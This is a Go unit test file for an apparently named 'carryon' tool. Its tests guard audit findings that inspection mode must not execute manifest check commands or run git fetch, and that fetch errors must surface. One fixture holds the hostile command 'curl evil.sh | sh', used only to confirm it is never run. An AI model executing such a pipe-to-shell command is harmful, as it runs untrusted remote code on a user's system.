package steps

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/arjunprakash027/carryon/internal/manifest"
)

// TestRunCheckInspectDoesNotExecute guards audit finding B-1:
// `carryon check` (Inspect) must never execute the manifest-provided check shell.
func TestRunCheckInspectDoesNotExecute(t *testing.T) {
	fr := &fakeRunner{
		shellFunc: func(script string) (string, string, error) {
			t.Fatalf("check shell command must not run during inspection: %q", script)
			return "", "", nil
		},
	}
	sctx := Context{OS: "linux", Runner: fr, Inspect: true}
	res, err := CheckRun(context.Background(), &manifest.RunStep{
		Cmd:   "some-command",
		Check: "curl evil.sh | sh",
	}, sctx)
	if err != nil {
		t.Fatalf("CheckRun: %v", err)
	}
	if res.Status != StatusUnknown {
		t.Fatalf("expected unknown during inspection, got (%+v)", res)
	}
	if !strings.Contains(res.Reason, "inspection") {
		t.Fatalf("expected reason to explain inspection skip, got %q", res.Reason)
	}
	if len(fr.calls) != 0 {
		t.Fatalf("inspection issued runner calls %v, want none", fr.calls)
	}

	// Non-inspect path still executes the check command.
	fr2 := &fakeRunner{}
	res, err = CheckRun(context.Background(), &manifest.RunStep{Cmd: "some-command", Check: "true"}, Context{OS: "linux", Runner: fr2})
	if err != nil || res.Status != StatusSatisfied || len(fr2.calls) != 1 {
		t.Fatalf("non-inspect check broken: (%+v, %v, calls=%v)", res, err, fr2.calls)
	}
}

// setupGitRepoWithOrigin creates a directory that looks like an existing clone of
// repoURL (dir + .git) so CheckGit proceeds to the remote/fetch stage.
func setupGitRepoWithOrigin(t *testing.T, repoURL string) string {
	t.Helper()
	dst := filepath.Join(t.TempDir(), "clone")
	if err := os.MkdirAll(filepath.Join(dst, ".git"), 0o755); err != nil {
		t.Fatal(err)
	}
	return dst
}

// TestGitCheckInspectSkipsFetch guards audit finding B-2:
// `carryon check` (Inspect) must not run `git fetch` even when update is true.
func TestGitCheckInspectSkipsFetch(t *testing.T) {
	const repoURL = "https://example.com/repo.git"
	dst := setupGitRepoWithOrigin(t, repoURL)

	fr := &fakeRunner{
		runFunc: func(_ string, args ...string) (string, string, error) {
			if len(args) >= 1 && args[0] == "remote" {
				return repoURL, "", nil
			}
			t.Fatalf("unexpected git invocation during inspection: %v", args)
			return "", "", nil
		},
	}
	sctx := Context{Runner: fr, ManifestDir: t.TempDir(), Inspect: true}
	res, err := CheckGit(context.Background(), &manifest.GitStep{
		Repo:   repoURL,
		Path:   dst,
		Update: true,
	}, sctx)
	if err != nil {
		t.Fatalf("CheckGit: %v", err)
	}
	if res.Status != StatusUnknown {
		t.Fatalf("expected unknown update status during inspection, got (%+v)", res)
	}
	if !strings.Contains(res.Reason, "fetch not run during inspection") {
		t.Fatalf("expected reason to explain skipped fetch, got %q", res.Reason)
	}
	for _, c := range fr.calls {
		if strings.HasPrefix(c, "git fetch") || strings.HasPrefix(c, "git rev-list") {
			t.Fatalf("inspection issued mutating/network call %q", c)
		}
	}
}

// TestGitFetchErrorSurfacesOnApply guards audit finding B-3:
// a failing fetch during apply must fail loudly with the underlying error,
// never be swallowed as "git fetch needed".
func TestGitFetchErrorSurfacesOnApply(t *testing.T) {
	const repoURL = "https://example.com/repo.git"
	dst := setupGitRepoWithOrigin(t, repoURL)

	fr := &fakeRunner{
		runFunc: func(_ string, args ...string) (string, string, error) {
			switch {
			case len(args) >= 1 && args[0] == "remote":
				return repoURL, "", nil
			case len(args) >= 1 && args[0] == "fetch":
				return "", "fatal: unable to access 'https://example.com/repo.git': Could not resolve host", errors.New("exit status 128")
			}
			return "", "", nil
		},
	}
	sctx := Context{Runner: fr, ManifestDir: t.TempDir()} // Inspect=false -> apply path
	res, err := CheckGit(context.Background(), &manifest.GitStep{
		Repo:   repoURL,
		Path:   dst,
		Update: true,
	}, sctx)
	if err == nil {
		t.Fatalf("expected fetch failure error, got (%+v)", res)
	}
	if res.Status != StatusFailed {
		t.Fatalf("expected failed status, got (%+v)", res)
	}
	msg := err.Error()
	if !strings.Contains(msg, "git fetch") || !strings.Contains(msg, "Could not resolve host") {
		t.Fatalf("expected actionable error with underlying cause, got %q", msg)
	}
}